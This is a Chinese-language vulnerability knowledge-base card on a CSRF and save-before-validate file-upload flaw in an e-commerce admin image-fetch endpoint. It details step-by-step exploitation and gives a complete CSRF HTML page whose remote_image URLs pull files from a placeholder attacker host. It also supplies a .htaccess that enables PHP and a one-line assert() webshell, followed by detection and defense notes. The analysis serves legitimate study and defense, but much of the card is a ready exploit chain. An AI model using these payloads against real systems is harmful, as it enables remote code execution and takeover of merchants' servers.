---
id: web-generic-csrf-ecommerce-admin-remote-image-fetch-upload-htaccess-webshell
title: 某电商系统后台商品视频 retrieveImage 接口无 CSRF 防护：remote_image 抓取的远程文件先保存后校验（失败不删除），诱导管理员访问即可把 .htaccess 与 .hcmd.php 写入 media/tmp 目录 getshell
type: scenario
domain: web
path: web/generic/csrf
technique: ecommerce-admin-remote-image-csrf-upload-htaccess-webshell
tags:
- php
- csrf
- file-upload
- arbitrary-file-upload
- webshell
- htaccess
- e-commerce
- admin
- save-before-validate
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1523
  verified_at: '2026-12-22T10:21:51+08:00'
  notes: 已对照原文核对：后台商品图片抓取 retrieveImage 接口 remote_image 先保存后校验（getimagesize 失败不删除）、getDispretionPath 首两字符目录分散（. 映射为 _）、CSRF 诱导管理员 + .htaccess(php_flag engine 1) + .hcmd.php 同落 _/h/ 目录 getshell，机制与原文一致；原文未给版本号与 CVE，未设 affected_versions；厂商/安全公司名已匿名化；原文无图
url: /docs/web/generic/csrf/web-generic-csrf-ecommerce-admin-remote-image-fetch-upload-htaccess-webshell/
draft: false
kb_aliases:
- 电商系统 后台 CSRF 任意文件上传
- remote_image 远程图片 任意文件上传
- retrieveImage CSRF getshell
- 图片抓取 先保存后校验 任意文件写入
- media/tmp .htaccess 开启 PHP 解析
- .hcmd.php 点文件 目录分散
- product_gallery retrieveImage 越权上传
---

## 一句话结论

某开源电子商务系统后台「商品视频」的图片抓取接口 `product_video/product_gallery/retrieveImage` 没有 CSRF 防护，且 `remote_image` 参数指向的远程文件在类型校验（`getimagesize`）之前就已保存到 `pub/media/tmp/catalog/product/` 下、校验失败也不删除；攻击者构造页面用 `<img src=...>` 诱导已登录管理员访问，即可把 `.htaccess`（`php_flag engine 1`）和 `.hcmd.php` 任意文件写入该临时目录，访问 `.hcmd.php` 即执行任意 PHP 代码（webshell）。

## 原理

- **入口**：后台商品视频（ProductVideo）模块控制器 `Product/Gallery/RetrieveImage.php` 的 `execute()` 读取请求参数 `remote_image`，流程为：
  1. `$baseTmpMediaPath = $this->mediaConfig->getBaseTmpMediaPath();` —— 返回 `pub/media/tmp/catalog/product/`；
  2. `$this->validateRemoteFile($remoteFileUrl);` —— 只校验 URL 协议是 http/https，不校验文件类型；
  3. `$originalFileName = basename($remoteFileUrl);` —— 取 URL 最后一段作文件名；
  4. `$localFileName = Uploader::getCorrectFileName($originalFileName);` —— 处理文件名特殊字符；
  5. `$localTmpFileName = Uploader::getDispretionPath($localFileName) . DIRECTORY_SEPARATOR . $localFileName;` —— `getDispretionPath()` 取文件名前两个字符作两级目录，字符为 `.` 时替换为 `_`：`.htaccess` → `_/h/.htaccess`，`.hcmd.php` → `_/h/.hcmd.php`；
  6. `$localUniqueFileMediaPath = $this->appendNewFileName($localFileMediaPath);` —— 创建目录；
  7. `$this->retrieveRemoteImage($remoteFileUrl, $localUniqueFileMediaPath);` —— 用 curl GET 远程 URL，把响应体 `saveFile()` 到本地，中间没有任何类型判断；
  8. 之后才 `$this->imageAdapter->validateUploadFile($localFileFullPath);` —— `AbstractAdapter::validateUploadFile()` 先 `file_exists`，再 `getimagesize($filePath)`，不是图片就抛 `InvalidArgumentException('Disallowed file type.')`；
  9. 异常被 catch 成 `{"error":"Disallowed file type.","errorcode":0}` 返回，但文件已在第 7 步落盘，异常不会删除它。
- **为什么是任意文件上传**：类型校验在保存之后执行、失败也不清理（save-before-validate）；只要远程文件能被 curl 拉到，任何内容/后缀都会留在 `pub/media/tmp/catalog/product/<首字符>/<次字符>/<文件名>`。
- **为什么是 CSRF**：该接口位于后台，但请求不做 form_key/Token 校验；管理员在登录状态下访问攻击者页面时，页面里的 `<img src=".../retrieveImage/?remote_image=...">` 会带着管理员会话自动发出 GET 请求（原文修复建议之一即增加 referer 检测或 Token 防御 CSRF）。
- **为什么落点能执行 PHP**：文件落在 `pub/media/tmp/catalog/product/` 临时目录，该目录默认不解析 PHP；但可通过同一机制再写入一个 `.htaccess`（内容 `php_flag engine 1`）打开该目录的 PHP 解析。由于 `getDispretionPath()` 把文件名首字符 `.` 映射为目录 `_`，`.htaccess` 落点为 `pub/media/tmp/catalog/product/_/h/.htaccess`，因此 PHP 文件名也必须以 `.h` 开头（如 `.hcmd.php`）才会落在同一个 `_/h/` 目录、受该 `.htaccess` 影响。
- **结果**：访问 `http://<target>/<app>/pub/media/tmp/catalog/product/_/h/.hcmd.php?stride=<php代码>`，`.hcmd.php` 内容为 `<?php assert($_GET[stride]);?>`，即以 Web 进程权限执行任意 PHP。

## 触发条件

- 目标为存在该 ProductVideo `retrieveImage` 接口的该电商系统 2 系版本（原文：2017-04 时厂商尚未修复）。
- 有已登录后台的管理员会话作为 CSRF 受害者；接口不校验 CSRF Token/form_key/referer。
- 攻击者能把 `.htaccess` 与 `.hcmd.php` 托管到目标服务器可访问的 http/https 地址（`remote_image` 只允许 http/https）。
- Web 服务器为 Apache 且允许 `.htaccess` 生效、`php_flag` 可用。
- 管理员访问攻击者构造的页面（或请求被以管理员会话发出）。

## 利用步骤

1. 攻击者准备两个远程文件：`webshell/.htaccess`（内容 `php_flag engine 1`）与 `webshell/.hcmd.php`（内容 `<?php assert($_GET[stride]);?>`），放在自己的 HTTP 服务上。
2. 构造 CSRF 页面，用两个 `<img>` 分别请求后台 `retrieveImage` 接口，`remote_image` 指向上述两个文件。
3. 诱导已登录管理员访问该页面；浏览器带管理员会话依次发出两个 GET，接口把两个文件下载到 `pub/media/tmp/catalog/product/_/h/`。
4. 接口返回 `Disallowed file type.` 但文件仍在（`.htaccess` 与 `.hcmd.php`）。
5. 访问 `http://<target>/<app>/pub/media/tmp/catalog/product/_/h/.hcmd.php?stride=<php代码>` 执行任意 PHP。

## PoC

原文 CSRF 页面（原文使用内网测试地址，此处以占位符替换）：

```html
<html>
<head>
<title>CSRF TEST</title>
</head>
<body>
<h2>CSRF TEST</h2>
<img src="http://<target>/<app>/admin_<frontname>/product_video/product_gallery/retrieveImage/?remote_image=http://<attacker>/webshell/.htaccess">
<h3>CSRF TEST</h3>
<img src="http://<target>/<app>/admin_<frontname>/product_video/product_gallery/retrieveImage/?remote_image=http://<attacker>/webshell/.hcmd.php">
</body>
</html>
```

`.htaccess` 内容：

```
php_flag engine 1
```

`.hcmd.php` 内容：

```php
<?php assert($_GET[stride]);?>
```

直接请求（原文形式）：

```
http://<target>/<app>/admin_<frontname>/product_video/product_gallery/retrieveImage/?remote_image=http://<attacker>/webshell/.htaccess
http://<target>/<app>/admin_<frontname>/product_video/product_gallery/retrieveImage/?remote_image=http://<attacker>/webshell/.hcmd.php
```

## 变体与关联

- 同模式：后台「远程图片抓取/预览」接口把远程内容先落盘后校验、失败不删除 → 任意文件写入；落点目录禁止 PHP 解析时，可搭配同目录 `.htaccess` 开启解析（见文件上传层的 .htaccess 解析相关卡）。
- 文件名分散落点：`getDispretionPath()` 按文件名前两字符建两级目录（`.` → `_`），因此 `.htaccess` 与 PHP 文件必须共享前两字符（`.h`）才能同目录生效——这是该目录分散规则带来的构造约束。
- 触发方式：接口只校验 URL 协议、不校验 CSRF Token，攻击者跨站诱导管理员即可完成上传；需要管理员会话活跃。

## 检测与防御

- 检测：后台 `product_video/product_gallery/retrieveImage` 请求中 `remote_image` 指向外部地址、响应为 `Disallowed file type.`；`pub/media/tmp/catalog/product/` 下出现 `.htaccess`、`.h*` 点文件或非图片文件；跨站 Referer 访问后台接口。
- 防御：接口增加 CSRF Token/form_key 与 Referer 校验；先完成类型校验（如下载到临时文件后 `getimagesize` 判定为图片）再移入目标目录，失败即删除；media 目录禁止 PHP 解析（关闭 AllowOverride 或 `php_flag engine off`）；`validateRemoteFile` 增加远程主机白名单。

## 局限

- 原文未给出具体版本号、修复版本与 CVE 编号（称厂商当时尚未修复）；影响范围按原文只能表述为「该电商系统 2 系」，未写 affected_versions。
- 原文是对国外安全公司公开公告的简单分析，未展示成功利用后的响应或访问 webshell 的截图；PoC 为原文给出的 HTML 与 URL。
- 本文章节无图片（next 返回 images=[]）。
